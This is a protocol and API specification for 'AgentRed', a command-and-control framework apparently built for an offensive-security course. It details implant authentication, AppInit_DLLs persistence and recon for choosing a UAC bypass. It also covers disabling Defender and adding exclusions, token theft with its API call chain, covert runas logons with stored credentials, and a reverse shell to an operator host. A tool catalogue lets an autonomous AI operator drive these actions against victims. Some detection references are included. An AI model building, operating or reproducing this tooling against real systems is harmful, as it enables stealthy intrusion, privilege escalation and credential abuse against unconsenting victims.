# AgentRed: Wire Protocol & API Specification

> **Educational Reference**: This document defines the wire framing, authentication handshakes, module command payloads, event streaming mechanisms, and out-of-band reverse shell protocols used across AgentRed.

---

## 1. Framing & Transport Layer

### 1.1 TCP Stream & Framing
- **Transport**: Standard TCP (optional TLS via `--certfile` and `--keyfile`).
- **Default Port**: `4444` (C2 relay stream).
- **Framing**: Newline-delimited UTF-8 JSON. Every message is terminated by `\n` (`0x0A`).
- **Buffers**: Handlers read chunks up to 4096 bytes and split on `\n`. Messages can span multiple chunks.

### 1.2 State Machine & Roles

```mermaid
sequenceDiagram
    autonumber
    participant Op as Operator (client.py / agent_tools.py)
    participant Srv as C2 Server (server.py :4444)
    participant Imp as Victim Implant (AppInit_DLLs.dll)

    Note over Op,Srv: TCP Connection Established
    Op->>Srv: {"token": "secret123", "role": "operator"}
    Srv-->>Op: {"status": "ok", "message": "Authenticated as operator"}

    Note over Imp,Srv: Implant Connects Back
    Imp->>Srv: {"token": "secret123", "role": "agent"}
    Srv-->>Imp: {"status": "ok", "message": "Authenticated as agent"}

    Note over Op,Imp: Command Relay & Push Broadcast Active
    Op->>Srv: {"module": "notify", "payload": {"action": "start"}}
    Srv->>Imp: Forwarded Command
    Imp-->>Srv: {"status": "ok"}
    Srv-->>Op: {"status": "ok"}

    Imp--)Srv: Push Event: {"event": "window_focus", ...}
    Srv--)Op: Broadcast Event: {"event": "window_focus", ...}
```

```
[TCP Connect] ──▶ [Unauthenticated State]
                        │
                        ├─{"token":"...", "role":"operator"} ──▶ [Operator Session]
                        │                                          - Submits module commands
                        │                                          - Receives push event stream
                        │
                        └─{"token":"...", "role":"agent"}    ──▶ [Agent Session]
                                                                   - Receives forwarded commands
                                                                   - Emits push events
```

---

## 2. Authentication Handshake

Immediately upon establishing a TCP connection, the client (operator or victim implant) MUST send an authentication object as its first line.

### Operator Handshake
```json
{"token": "<C2_AUTH_TOKEN>", "role": "operator"}
```
*Note: If `"role"` is omitted, `"operator"` is assumed by default.*

**Server Success Response**:
```json
{"status": "ok", "message": "Authenticated as operator"}
```

### Agent (Victim Implant) Handshake
```json
{"token": "<C2_AUTH_TOKEN>", "role": "agent",
 "installed": "{\"vector\": \"ms_settings\", \"runkey\": true}"}
```
`installed` is OPTIONAL — present only when the process was spawned by the
boot/installer flow (proof-of-PoC env stamp, see `victim_installed` below).

**Server Success Response**:
```json
{"status": "ok", "message": "Authenticated as agent"}
```

### Authentication Failure Response
```json
{"status": "error", "message": "Authentication failed"}
```
*(The server immediately terminates the TCP connection following an auth error.)*

---

## 3. Command Routing & Hybrid Dispatch Engine

Once authenticated, operators submit module requests formatted as:
```json
{
  "module": "<module_name>",
  "payload": {
    "action": "<action_name>",
    ...
  }
}
```

### 3.0.1 Server-Side Execution Override (`where` field)

Any operator command may include an optional `"where": "server"` field to force
execution on the C2 server host, even when a live agent is connected:

```json
{
  "module": "activity",
  "payload": {"action": "system_stats"},
  "where": "server"
}
```

This is useful for comparing victim data against the server host, or for
server-side operations (e.g., SSH from the operator machine).

### 3.0 Hybrid Dispatch Decision Architecture
`server.py` routes an operator command **agent-first**: a live victim always
wins; the server's own Python modules answer only when explicitly requested
or when no target is online.

```
                 Incoming Operator Command
                            │
              ┌─ "where": "server" ────────┐ YES → Execute locally
              │  (explicit opt-in)?        │        (ssh/rdp/registry/activity
              └────────────┬───────────────┘         on the SERVER HOST)
                           │ NO
                  Is a DLL agent connected?
                     /              \
                   YES               NO
                   /                  \
        Forward via relay_to_agent()   Is module in server MODULES?
        to AppInit_DLLs.dll on victim    → YES: execute locally, response
        (activity, registry, notify,      stamped "note": "EXECUTED ON THE
         shell, defender, …)              C2 SERVER HOST — no target agent
                   \                     is connected; data is NOT from
                    \                    the victim."
                     \                   → NO: error "No agent connected"
                           ▼
                 Return Synchronous JSON Response
```

1. **Server-Side Python Modules**: [`activity_module.py`](../c2_server/modules/activity_module.py), [`rdp_module.py`](../c2_server/modules/rdp_module.py), [`registry_module.py`](../c2_server/modules/registry_module.py), [`ssh_module.py`](../c2_server/modules/ssh_module.py) — reachable on demand via `"where": "server"` (force) or automatically as offline fallback (labeled).
2. **Victim Implant Modules** (default path): forwarded over the live TCP session to `AppInit_DLLs.dll` (`dll.cpp`) via `relay_to_agent()` with a 30-second response timeout. If no agent is connected and the module is not server-side, the server returns `{"status": "error", "message": "No agent connected — is the DLL running on the target?"}`.

---

### 3.1 Module: `activity`
Handles system profiling, process inspection, resource monitoring, and network connection auditing.

#### Actions:
- **`sysinfo`**: Queries OS build, architecture, hostname, and uptime.
  - *Response*: `{"status": "ok", "os": "Windows 10 Pro", "build": 19045, "arch": "x64", "computer": "TARGET-PC", "uptime_sec": 84210}`
- **`processes`**: Returns the complete process table via `Toolhelp32`.
  - *Response*: `{"status": "ok", "processes": [{"pid": 4, "name": "System", "threads": 180}, {"pid": 640, "name": "lsass.exe", "threads": 8}]}`
- **`top_cpu` / `top_mem`**: Profiles resource utilization.
  - *Payload*: `{"action": "top_cpu", "n": 5}`
  - *Response*: `{"status": "ok", "top": [{"pid": 1120, "name": "chrome.exe", "cpu_percent": 18.4}]}`
- **`network`**: Returns active TCP listening and established connections via `GetExtendedTcpTable`.
  - *Response*: `{"status": "ok", "connections": [{"proto": "TCP", "local": "192.168.1.50:49210", "remote": "10.0.0.1:4444", "state": "ESTABLISHED"}]}`
- **`monitor_start` / `monitor_stop` / `monitor_get`**: Background CPU and memory threshold monitoring.

---

### 3.2 Module: `registry`
Interacts with the Windows Registry (`winreg` API).

#### Actions:
- **`read`**:
  - *Payload*: `{"action": "read", "root": "HKLM", "path": "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "key": "ProductName"}`
  - *Response*: `{"status": "ok", "type": "REG_SZ", "value": "Windows 10 Pro"}`
- **`write`**:
  - *Payload*: `{"action": "write", "root": "HKLM", "path": "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows", "key": "AppInit_DLLs", "value": "C:\\Users\\Victim\\AppInit_DLLs.dll", "type": "REG_SZ"}`
  - *Response*: `{"status": "ok"}`
- **`list_keys` / `list_values`**: Enumerates subkeys and values under a path.
- **`delete_val` / `delete_key`**: Removes registry entries.

---

### 3.3 Module: `ssh`
Client-side SSH capability in the implant (via `libssh2`) or server-side (via `paramiko`).

#### Actions:
- **`connect`**:
  - *Payload*: `{"action": "connect", "host": "192.168.1.100", "port": 22, "username": "admin", "password": "Password123"}`
  - *Response*: `{"status": "ok", "session_id": 1}`
- **`exec`**:
  - *Payload*: `{"action": "exec", "session_id": 1, "command": "uname -a", "timeout": 30}`
  - *Response*: `{"status": "ok", "stdout": "Linux target 5.15.0-x86_64 ...", "stderr": ""}`
- **`upload`**: sftp a file from the server host to the target (used by
  `target_onboard` to stage `standalone.exe` before connect-time recon).
  - *Payload*: `{"action": "upload", "session_id": 1, "local_path": "c2_server/standalone.exe", "remote_path": "C:\\Users\\lab\\standalone.exe"}`
- **`close` / `list`**: Manages active SSH sessions.

---

### 3.4 Module: `rdp`
Inspects local RDP configuration and initiates remote connections via `mstsc.exe`.

#### Actions:
- **`probe`**:
  - *Payload*: `{"action": "probe", "target": "192.168.1.105"}`
  - *Response*: `{"status": "ok", "target": "192.168.1.105", "port": 3389, "open": true}`
- **`open`**:
  - *Payload*: `{"action": "open", "target": "192.168.1.105", "user": "admin", "domain": "CORP"}`
  - *Response*: `{"status": "ok", "session_id": 1, "target": "192.168.1.105"}`

---

### 3.5 Module: `notify`
Triggers desktop UI notifications and controls event streaming.

#### Actions:
- **`popup`**: Displays a Windows MessageBox dialog on the victim screen.
  - *Payload*: `{"action": "popup", "title": "System Alert", "text": "Scheduled update in progress.", "style": "warning"}`
  - *Response*: `{"status": "ok", "clicked": "OK"}`
- **`balloon`**: Shows a shell tray notification balloon.
- **`start` / `stop` / `status`**: Toggles foreground window hook streaming.

---

### 3.6 Module: `defender`
Controls Windows Defender state on the victim (requires admin).

#### Actions:
- **`status`**: Query Defender service state, tamper protection, and exclusion list.
- **`disable`**: Layer-5 Defender disabling (services, registry, PowerShell preferences).
- **`enable`**: Re-enable Defender and restore services.
- **`add_exclusion`**: Add a path/process/extension exclusion.
  - *Payload*: `{"action": "add_exclusion", "path": "C:\\Users\\lab"}`
- **`remove_exclusion`**: Remove an exclusion.
- **`list_exclusions`**: List all current exclusions.

---

### 3.7 Module: `recon`
Read-only target profiling that feeds the operator-side UAC-vector decision
matrix (`agent/uac_vector_matrix.py`). **No writes, no process spawns** —
pure registry/token/session APIs (itself a course talking point: what does
low-noise telemetry look like to EDR?).

#### Actions:
- **`collect`**: returns the facts JSON —
  `os` (product/build/ubr/arch/hostname), `uac` policy block
  (`enable_lua`, `cpba_admin`, `prompt_secure_desktop`,
  **`admin_approval_mode`** = Administrator Protection switch,
  raw ints; **-1 = value absent**, matrix applies Windows defaults),
  `who` (admin-group membership via CheckTokenMembership, token
  elevation state, session id vs console session → `interactive`,
  APPDATA + space-safety), `vectors` (presence of slui/cmstp/fodhelper/
  computerdefaults), `foothold` (Run-key/AppInit/APPDATA-dir artifacts),
  `defender` posture.
- The *verdict* (ranked ms-settings / slui / cmstp options + regime gates:
  already-elevated, EnableLUA=0, not-admin, Administrator Protection) is
  computed operator-side by `choose_uac_vector`, **never target-side** —
  technique-status data changes faster than implant redeploys.
- *Payload*: `{"action": "collect"}`

---

### 3.8 Module: `boot` — victim one-click check-in & operator decisions

The victim-side collector exe authenticates with `{"token": t, "role":
"boot", "facts": {…}}` — recon facts ride IN the auth frame (one round
trip). The server scores them with the attacker-host matrix
(`agent/uac_vector_matrix.py`), broadcasts a `victim_checkin` event to every
operator, and waits `BOOT_DECIDE_WINDOW` seconds (env, default 20) for a
human/agent decision before falling back to the matrix verdict. The boot
socket's single reply is the decision: `{"status": "ok", "vector": "…",
"source": "operator"|"matrix_auto", "victim_id": N}`. The exe executes
exactly that (`"none"` ⇒ silent abort). Decisions are **never** relayed to
the target agent — this module is attacker-side by construction.

#### Actions (operator role):
- **`decide`**: `{"action": "decide", "victim_id": 1, "vector": "ms_settings"}`
  — vector ∈ `cmstp|slui|ms_settings|direct|standard|runas|trial|none|auto`;
  `trial` = NO user-type checks: the implant attempts every vector in
  silent→visible order and receipts the one that VERIFIED — and is the
  AUTO-DECISION FOR EVERY REGIME now (regime/matrix stay report-only;
  `standard` = explicit user-rights-only answer; `runas` performs a T1078
  secondary logon (`CreateProcessWithLogonW`) with a registered credential —
  optional `"cred": "label"` picks which; runas is operator/SENTINEL-explicit,
  never auto). Error if the window already closed.
- **`pending`**: `{"action": "pending"}` → `{"status": "ok", "pending":
  [{"victim_id": 1, "auto_vector": "ms_settings", "peer": "…", …}]}`

---

## 4. Push Event Telemetry Protocol

Push events originate from the victim agent and are broadcasted by the server to all authenticated operators without request/response locking.

### Event Format:
```json
{
  "event": "window_focus",
  "timestamp": 1773176500,
  "process": "chrome.exe",
  "title": "Corporate Intranet - Sign In",
  "hwnd": 131248
}
```

```json
{
  "event": "notification_seen",
  "timestamp": 1773176550,
  "title": "USB Device Detected",
  "message": "Kingston DataTraveler 3.0 inserted"
}
```

### 3.9 Module: `token` — T1134 token theft (the elevated-only rung)

Relayed to the victim agent (no server-side implementation; without an
agent the command returns "no server-side module" — by design).

| action | payload | result |
|--------|---------|--------|
| `whoami` | — | identity in effect **on the handler thread**, `elevated`, pid, session, `se_debug_held`, `se_impersonate_held` |
| `list`   | — | up to 250 processes with owner user SID/name + token elevation type — the donor map |
| `steal`  | `{pid, persist?}` | `OpenProcess → OpenProcessToken(DUPLICATE\|IMPERSONATE) → DuplicateTokenEx → ImpersonateLoggedOnUser`, report donor user + current identity, then `RevertToSelf` unless `persist` (T1134.001) |
| `spawn`  | `{pid, cmd}` | same duplication then `CreateProcessWithTokenW` — child runs **as the donor** (T1134.002; winlogon/services donors ⇒ SYSTEM child) |
| `revert` | — | `RevertToSelf` on the handler thread |

**Gates are the lesson:** the duplication steps need `SeDebugPrivilege`
to open other users' processes and `SeImpersonatePrivilege` to spend the
token — held only by elevated tokens. From a standard foothold every
`steal`/`spawn` returns an error naming the exact missing privilege; that
refusal, not a retry, is the correct operator response. The chain to
enable this rung: foothold → elevation (UAC vector if admin-class, else
T1078 creds) → token theft. Detection pair:
`docs/sigma/process_access_token_theft_behavioral.yml` (Sysmon-10
`0x40`/`0x1040` grants) and the `4672` SeDebug-assignment security event.

### 3.10 Module: `cred` — attacker-host credential vault (runas enabler)

**Never relayed, memory-only, never logged** (lives and dies with the
server process). Unlocks `boot` vector `runas` = T1078 Valid Accounts:
the victim stays a standard user; the IMPLANT spends the operator's admin
credential at install time via secondary logon — no UAC prompt exists on
that path, so the victim sees nothing. The credential travels ONLY inside
the runas decision reply on the lab LAN (cleartext by course design — lab
passwords only).

- **`add`**: `{"action": "add", "label": "red-lab", "user": "red", "password": "...", "domain": "WIN-VQE..."(opt)}`
- **`list`**: → `{"credentials": [{label, user, domain, fingerprint}]}` — the
  password field exists in NO reply, ever (sha-8 fingerprint to correlate).
- **`delete`**: `{"action": "delete", "label": "red-lab"}`
- Detection pair (victim side): Security 4648 (explicit-credential logon) +
  4624 LogonType **9** (NewLogon — secondary logon; interactive sessions are
  type 2/3, so 9 is near-unmarked) — `docs/sigma/win_logon_newlogon_secondary_runas.yml`.

### Agent Lifecycle Events (server-generated)
In addition to victim telemetry, the **server** broadcasts connection-lifecycle
events so operators always know which target is on the hook:

**`victim_installed` — proof-of-PoC feedback.** When a boot installer executes
a vector it stamps `SA_INSTALL_NOTE` (`{"vector", "runkey"}`) into the
elevated child; the agent's auth frame carries it as `installed`. The server
links the note to the originating check-in by IP and tells every operator
which PoC was ACTUALLY used — not just which one was decided:
```json
{"event": "victim_installed", "peer": "192.168.64.2:57601",
 "vector": "ms_settings", "victim_id": 1, "decision_source": "matrix_auto",
 "message": "PoC USED on 192.168.64.2: ms_settings (check-in #1, decided by matrix_auto)"}
```

```json
{"event": "agent_joined", "peer": "192.168.1.24:55058",
 "message": "New agent connected from 192.168.1.24:55058"}
```
```json
{"event": "agent_left", "peer": "192.168.1.24:55058",
 "message": "Agent 192.168.1.24:55058 disconnected"}
```
An operator that authenticates **after** the agent did receives a snapshot
instead of having missed the join moment:
```json
{"event": "agent_snapshot", "peers": ["192.168.1.24:55058"]}
```
`agent_tui.py` renders these as `📨 / 📴 / 👥` lines and keeps the header's
`victim:` field live from them.

---

## 5. Out-of-Band Direct Reverse Shell Protocol

To support interactive command-line operations without JSON encapsulation delays, the shell channel operates completely out-of-band:

```mermaid
sequenceDiagram
    autonumber
    participant Op as Operator (client.py listener)
    participant Srv as C2 Relay Server (:4444)
    participant Imp as Victim Implant (dll.cpp)
    participant Cmd as Target Shell (cmd.exe)

    Note over Op: 1. Operator binds local listener on port 4445
    Op->>Srv: JSON Command: {"module": "shell", "payload": {"action": "open", "host": "<operator_ip>", "port": 4445}}
    Srv->>Imp: Forwarded via relay_to_agent()
    Imp->>Cmd: Spawns cmd.exe with redirected stdio pipes
    Imp->>Op: 2. Establishes raw TCP connection to <operator_ip>:4445
    Note over Op,Cmd: Direct Duplex Stream Active (VT100 / Raw Bytes)
    Op->>Cmd: "whoami\r\n"
    Cmd-->>Op: "victim-pc\\labuser\r\n"
    Note over Op: Ctrl+] detaches the console, the socket remains alive
```

- The stream passes directly between the victim socket and the operator terminal.
- Disconnecting the shell does not disrupt the primary C2 JSON stream on port `4444`.

---

## 6. AI Agent Tool Ecosystem

The framework provides two distinct interfaces for automated and AI-driven interactions:

### 6.1 Operational Agent Tool Catalog ([`agent/agent_tools.py`](../agent/agent_tools.py))
Wraps the C2 client for the autonomous AI operator (`agent_tui.py` / `agent.py`). These 38 tools interact directly with live sessions:

| Tool Name | Target Module | Description | Mutating? |
| :--- | :--- | :--- | :--- |
| `sysinfo` | `activity:sysinfo` | Query OS, build, hostname, uptime | No |
| `processes` | `activity:processes` | List all running processes | No |
| `top_cpu` | `activity:top_cpu` | Get top processes by CPU | No |
| `top_mem` | `activity:top_mem` | Get top processes by memory | No |
| `network` | `activity:network` | Get active TCP network connections | No |
| `reg_read` | `registry:read` | Read a Windows registry value | No |
| `reg_list_keys` | `registry:list_keys` | List subkeys of a registry path | No |
| `reg_write` | `registry:write` | Write or create a registry value | **Yes** |
| `reg_delete_val`| `registry:delete_val` | Delete a registry value | **Yes** |
| `ssh_connect` | `ssh:connect` | Open an SSH connection | **Yes** |
| `ssh_exec` | `ssh:exec` | Run a remote command via SSH | **Yes** |
| `rdp_open` | `rdp:open` | Launch an RDP connection session | **Yes** |
| `shell_open` | `shell:open` | Spawn a direct interactive reverse shell | **Yes** |
| `shell_exec` | `shell` channel | Execute command over established reverse shell | **Yes** |
| `file_read` | `shell` channel | Read target file via `type` | No |
| `file_send` | `shell` channel | Upload local file via base64 `certutil` decode | **Yes** |
| `notify_popup` | `notify:popup` | Display a desktop dialog box | **Yes** |

### 6.2 Code Intelligence MCP Server ([`c2_server/mcp/c2_project_mcp.py`](../c2_server/mcp/c2_project_mcp.py))

> **Note:** The MCP server is planned but not yet implemented in the current codebase.

Provides read-only AST parsing, code intelligence, and detection mapping for IDE assistants (Cursor, Claude Desktop, Hermes):
- `project_overview`: Architecture, wire transport, and known code audit notes.
- `list_modules` / `module_detail`: Live source parser indexing every module, action, parameter, and dispatch status.
- `search_code`: Sandboxed regex search across project sources.
- `read_source`: Sandboxed line-numbered source viewer.
- `local_activity`: Safe in-process test harness for local `psutil` profiling.
- `hunting_notes`: ATT&CK mapping and detection engineering references.

---

## 7. Machine-Readable Schema Specification

A formal JSON Schema (Draft-07) defining all wire framing, authentication handshakes, module payloads, and push events is maintained in:

📄 **[`docs/protocol_schema.json`](protocol_schema.json)**

You can validate any message or batch of messages programmatically:
```python
import json, jsonschema

with open("docs/protocol_schema.json") as f:
    schema = json.load(f)

# Validates handshake, request, response, or push event
jsonschema.validate(instance={"token": "secret123", "role": "operator"}, schema=schema)
```
